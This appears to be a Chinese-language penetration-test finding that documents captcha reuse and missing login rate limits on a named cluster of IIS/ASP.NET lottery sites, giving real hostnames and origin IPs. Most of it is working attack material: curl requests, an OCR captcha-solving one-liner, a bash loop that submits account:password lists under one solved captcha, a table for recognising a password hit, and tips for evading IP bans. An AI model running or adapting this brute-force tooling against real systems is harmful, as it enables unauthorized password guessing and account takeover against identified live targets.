# IIS/ASP.NET 旧版彩票站群（7761B/12579B 构建）—— 图码永不作废 + 零登录频控

## 0. 指纹与适用面

- 目标：IIS 前置的旧 ASP.NET 彩票站群会员端。vhost 形如 `<品牌码>-ktv55.mm5555.co` / `<品牌码>-lys8.mm5555.co`；运营侧按页面字节数把该批构建称作 **7761B / 12579B**（与本运营方 nginx 前置的 7357B / 7827B 新构建区分）。
- 源站 IP **会漂移**：实测见过 `177.4.34.52`、`206.119.87.20`。现查 DNS/DoH，不要写死。
- 会话：`.AspNetCore.Session`（`CfDJ8` 前缀，DataProtection 加密的会话 Cookie），匿名即可拿到。
- 两个接口：
  - `GET /Free/VCode?_=<ts>` → 200 `image/jpeg`（≈1439~1648B，FFD8 开头），4 位数字图码，同响应 `Set-Cookie: .AspNetCore.Session=...`
  - `POST /Member/AjaxLogin?_=<ts>` → JSON，`{"State":3,"Msg":"...","Url":"/Home/Indexx","LoginInfo":{...}}`
- 本族与同运营方其它构建的判据**不能混用**：
  - 7357B / 7827B（nginx 前置）：登录失败 7~9 发即 403 / 11448B「访问地区受限·多次登录失败」，按客户端 IP 全局共享封禁桶。
  - 本族（旧 IIS/ASP.NET，7761B/12579B）：实测 **69 发零 403、零锁定文案**，没有可观测的失败桶。

## 1. 核心事实（本条要证明的东西）

1. 图码只与 `.AspNetCore.Session` 绑定，**校验通过后不作废、不消费、不绑账号**；
2. `/Member/AjaxLogin` 直连**不进入任何登录失败桶**，也**没有按账号锁定**（无「还可以登陆N次」类提示，无 403）。

⇒ 一次取码（一次 OCR）即可对**任意多个账号 × 任意多组口令**做在线比对，图码层与频控层同时失效。

## 2. 前置条件

1. 能访问该 vhost：必须钉 **SNI + Host**；裸 IP 直连会 404 或落到默认站。
2. `pip install ddddocr`，且能识别该站 4 位数字图码（本族 OCR 难度低）。
3. 一条未进封禁桶的出口（先用 `GET /` 或 `GET /Free/VCode` 验活；403 页可能伪装成「访问地区受限」）。
4. 零凭据。

## 3. 复现步骤（curl，约 2 分钟）

```bash
HOST=<品牌码>-ktv55.mm5555.co      # 必须与证书/绑定一致
IP=177.4.34.52                     # 现查，会漂移
JAR=$(mktemp); VC=$(mktemp)
```

### 3.1 取码（记 Cookie，码与 jar 必须配套）

```bash
curl -sS -k --noproxy '*' --resolve "$HOST:443:$IP" \
     -c "$JAR" -b "$JAR" \
     "https://$HOST/Free/VCode?_=$(date +%s%N)" -o "$VC" \
     -w 'meta: %{http_code} %{size_download} %{content_type}\n'
# 实测: meta: 200 1648 image/jpeg   （文件头 FFD8）
#       Set-Cookie: .AspNetCore.Session=CfDJ8HWpjUwBGB1HrJZEFYqVEn7...

CODE=$(python -c "import ddddocr,sys;print(''.join(c for c in ddddocr.DdddOcr(show_ad=False).classification(open(sys.argv[1],'rb').read()) if c.isdigit())[:4])" "$VC")
echo "code=$CODE"      # 实测: 8356
```

### 3.2 提交一次（验证码通过 → 进入口令比对）

```bash
curl -sS -k --noproxy '*' --resolve "$HOST:443:$IP" \
     -c "$JAR" -b "$JAR" -X POST "https://$HOST/Member/AjaxLogin?_=1" \
     -H 'X-Requested-With: XMLHttpRequest' \
     -H 'Content-Type: application/x-www-form-urlencoded' \
     --data-urlencode 'account=admin' \
     --data-urlencode 'password=P@ssw0rd' \
     --data-urlencode "code=$CODE" \
     --data-urlencode 'mfacode=' -D -
```

实测回显：

```
HTTP/1.1 200 OK            (body 182 字节)
{"State":3,"Msg":"登录出错","Url":"/Home/Indexx","LoginInfo":{"PreviousIP":null,"CurrentIP":null,"ValidType":0,"LastWeekNewChildAccountCount":0,"ThisWeekNewChildAccountCount":0}}
SHA1(E544120527E006AB0AD797C60CCF98EE614571C6)
```

### 3.3 关键实验：同码 + 同会话连投（证明码不作废、无频控）

保持 `$JAR` 与 `$CODE` **完全不变**，只换 `account/password` 连投：

```bash
#!/usr/bin/env bash
# captcha_reuse_probe.sh <host> <ip> <jar> <code> <pairs.txt>
# pairs.txt 每行: account:password ；建议 ≥30 行（实测 38 组唯一组合 / 69 发）
set -u
HOST=$1; IP=$2; JAR=$3; CODE=$4; LIST=$5
i=0
while IFS=: read -r ACC PWD; do
  [ -z "$ACC" ] && continue
  i=$((i+1))
  curl -sS -k --noproxy '*' --resolve "$HOST:443:$IP" \
       -c "$JAR" -b "$JAR" -X POST "https://$HOST/Member/AjaxLogin?_=$(date +%s%N)" \
       -H 'X-Requested-With: XMLHttpRequest' \
       -H 'Content-Type: application/x-www-form-urlencoded' \
       --data-urlencode "account=$ACC" \
       --data-urlencode "password=$PWD" \
       --data-urlencode "code=$CODE" \
       --data-urlencode 'mfacode=' \
       -o body.bin -w "%{http_code} %{size_download} %{time_total}\n" \
       | while read -r ST LEN T; do
           echo "[$i] $ACC http=$ST len=$LEN t=$T sha1=$(sha1sum body.bin | cut -d' ' -f1) $(cat body.bin)"
         done
  sleep 0.5
done < "$LIST"
```

实测（2026-11-06 11:13~11:18）：69 发全部 `200 / 182 / SHA1 E544120527… / "State":3`，**没有一发落到 State=5**，**没有一发 403**，也没有任何「还可以登陆N次」/锁定文案。

### 3.4 负控（必做，否则判据不成立）

同一环境，把 `code` 去掉或置 `0000`：

```bash
curl ... --data-urlencode 'code=0000' ...
```

实测：`200 / 198B / SHA1 AFD0B9C38478C880FF900DB472B7D7F734D967CE / {"State":5,"Msg":"请输入正确的验证码!"}`

⇒ State=5 分支真实存在，所以 3.3 的 69 发 State=3 证明的是「码一直被接受」，不是「判据失效」。

### 3.5 跨 vhost / 跨主机铺码（可选，放大面）

同一运营方旧族 vhost 共享 DataProtection key ring 与服务器端会话存储：把 3.1 拿到的同一条 `.AspNetCore.Session` 直接投另一台 vhost 的 `/Member/AjaxLogin`（例如 `69820165-lys8.mm5555.co` → 206.119.87.20），仍被接受、仍返 `State=3`。详见条目 `iis10-asp.net-core-旧版彩票站群-7-个租户-vhost-跨两台主机-共享-dataprotectio`。

## 4. 判据表

| 现象 | 判定 |
|---|---|
| `200 / 182B / "State":3`（Msg 可能是「记录不存在」或「登录出错」，**不要只看 Msg**） | 图码已通过、已进入口令比对 |
| `200 / 198B / "State":5` +「请输入正确的验证码!」 | 图码未被接受（OCR 错 / 无码 / 换过会话）→ 本次作废，重取图再说 |
| 出现新的会话凭据 / 非 182B / 跳到 `/Home/Indexx` 等登录后页面 | 口令可能命中，停手复核 |
| `403` + 「访问地区受限 / 多次登录失败」 | 该出口进了封禁桶（本族实测未触发；7357B/7827B 新构建 7~9 发即触发）→ 换真实出口 |
| 全是 HTML 非 JSON | 路径大小写错 / 不是这族 / 没钉到真 vhost |

**核心判据**：同 `$CODE` + 同 `$JAR` 连投 ≥30 发后，State=3 一次都没退化成 State=5，且无 403 ⇒ 图码未消费 + 无频控，成立。

## 5. 失败时的常见原因

| 症状 | 原因 / 处理 |
|---|---|
| 第 2 发起就全 State=5 | 换了 Cookie jar / 用了新进程丢了 `-c -b`；本族码与会话绑定，**必须**全程同一 jar |
| 偶发 State=5 | 图码有时效（分钟级），长时间跑要重新取图；但**已通过的码在同一会话内不会因提交次数作废** |
| 全部 State=5 且负控也是 5 | OCR 结果不对（先人工比对一张）；或该 vhost 换了构建 |
| 404 / 证书错误 / 内容像别的站 | 没钉 SNI+Host，或代理用了 `socks5h://`（远端解析）→ 用 `socks5://` + `--noproxy ""` |
| 403 | 出口已进封禁桶 → 换真实出口 IP |
| 响应始终 182B 但 State 不是 3 | 换构建了，先用 3.4 负控重新标定 |

## 6. 影响与边界

- 影响：图码（防自动化）与频控/锁定（防爆破）两层节流同时失效 → 对管理员账号可做**无上限在线口令猜测**，成本仅为「每 N 分钟重取一张码」。
- 不产出：不直接给会话/权限，仍需口令命中；本条只证明通道可无限打。
- 与相邻条目的分工：
  - `iis-aspnet-old-lottery-member-ajaxlogin-state3-account-oracl`（615）：State=3 vs State=5 判**账号是否存在**。
  - `iis10-asp.net-core-旧版彩票站群-7-个租户-vhost-跨两台主机-共享-dataprotectio`（618）：会话/图码**跨 vhost 跨主机**共享。
  - 本条（1025）：同会话内**图码永不作废** + **无失败桶/无锁定**，因此单枚码可承载 N 次比对。

## 7. 来源

- 任务：task#19（目标 `https://6434046576-xy5.mm555.co/`），finding 1025，`verdict=verified` / `status=confirmed`。
- 实测实例：`11247859-ktv55.mm5555.co`（177.4.34.52:443）取码；跨主机复核 `69820165-lys8.mm5555.co`（206.119.87.20:443）。
- 原始台账：`D:\Atrex\ARTEX\ARTEX\app\data\tasks\19\i_oldcred\r.jsonl`（79 条 JSONL，逐发 status/len/SHA1/State/Msg/ms）。